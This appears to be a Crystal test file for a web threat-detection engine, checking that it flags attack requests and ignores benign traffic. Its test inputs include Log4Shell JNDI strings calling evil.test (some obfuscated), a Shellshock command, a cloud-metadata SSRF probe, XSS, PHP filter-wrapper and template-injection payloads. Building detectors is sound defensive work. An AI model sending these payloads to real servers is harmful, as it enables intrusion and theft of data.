require "./spec_helper"

describe ThreatEngine do
  it "detects Log4Shell, Shellshock, SSRF, XSS, PHP wrappers and SSTI" do
    ThreatEngine.evaluate("/", "${jndi:ldap://evil.test/a}", false).tag.should eq("Log4Shell")
    ThreatEngine.evaluate("/", "Mozilla", false, "https://example.test/?q=${${lower:j}ndi:rmi://evil.test/x}").tag.should eq("Log4Shell")
    ThreatEngine.evaluate("/", "${${::-j}${upper:n}di:dns://evil.test/x}", false).tag.should eq("Log4Shell")
    ThreatEngine.evaluate("/cgi-bin/test", "() { :; }; /bin/id", false).tag.should eq("Shellshock")
    ThreatEngine.evaluate("/proxy?url=http://169.254.169.254/latest/meta-data/", "Mozilla", false).tag.should eq("SSRF Probe")
    ThreatEngine.evaluate("/search?q=%3Cscript%3Ealert(1)%3C/script%3E", "Mozilla", false).tag.should eq("XSS")
    ThreatEngine.evaluate("/home", "Mozilla", false, "javascript:alert(1)").tag.should eq("XSS")
    ThreatEngine.evaluate("/view?file=php://filter/convert.base64-encode/resource=index.php", "Mozilla", false).tag.should eq("PHP Wrapper")
    ThreatEngine.evaluate("/render?name={{7*7}}", "Mozilla", false).tag.should eq("SSTI")
    ThreatEngine.evaluate("/debug?x=__class__", "Mozilla", false).tag.should eq("SSTI")
  end

  it "detects expanded sensitive probes and modern scanners" do
    ThreatEngine.evaluate("/.ssh/authorized_keys", "Mozilla", false).tag.should eq("Sensitive Probe")
    ThreatEngine.evaluate("/server-status", "Mozilla", false).tag.should eq("Sensitive Probe")
    ThreatEngine.evaluate("/", "nuclei/3.2.0", false).tag.should eq("Scanner Tool")
    ThreatEngine.evaluate("/", "ffuf/2.1", false).tag.should eq("Scanner Tool")
    ThreatEngine.evaluate("/", "gobuster/3.6", false).tag.should eq("Scanner Tool")
  end

  it "avoids false positives on benign paths, referrers and browsers" do
    [
      {"/", "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/130.0.0.0 Safari/537.36", "https://google.com/"},
      {"/docs/sql-guide?page=2&sort=asc", "Mozilla/5.0 Firefox/132.0", "https://micutu.com/blog"},
      {"/api/v1/users/42?fields=name,email", "Googlebot/2.1", "-"},
      {"/assets/bundle.min.js", "Mozilla/5.0 Safari/605.1.15", "https://example.com/app"},
      {"/downloads/report-2026.pdf", "Claude-SearchBot/1.0", "-"},
      {"/blog/understanding-templates-and-classes", "Mozilla/5.0", "-"},
    ].each do |path, ua, ref|
      eval = ThreatEngine.evaluate(path, ua, false, ref)
      eval.is_threat.should be_false
      eval.score.should eq(0)
    end
  end

  it "exposes a consistent rule catalog" do
    catalog = ThreatEngine.catalog
    catalog.size.should eq(12)
    catalog.map(&.id).uniq.size.should eq(catalog.size)
    catalog.all? { |r| (1..100).includes?(r.score) && !r.description.empty? }.should be_true
  end
end
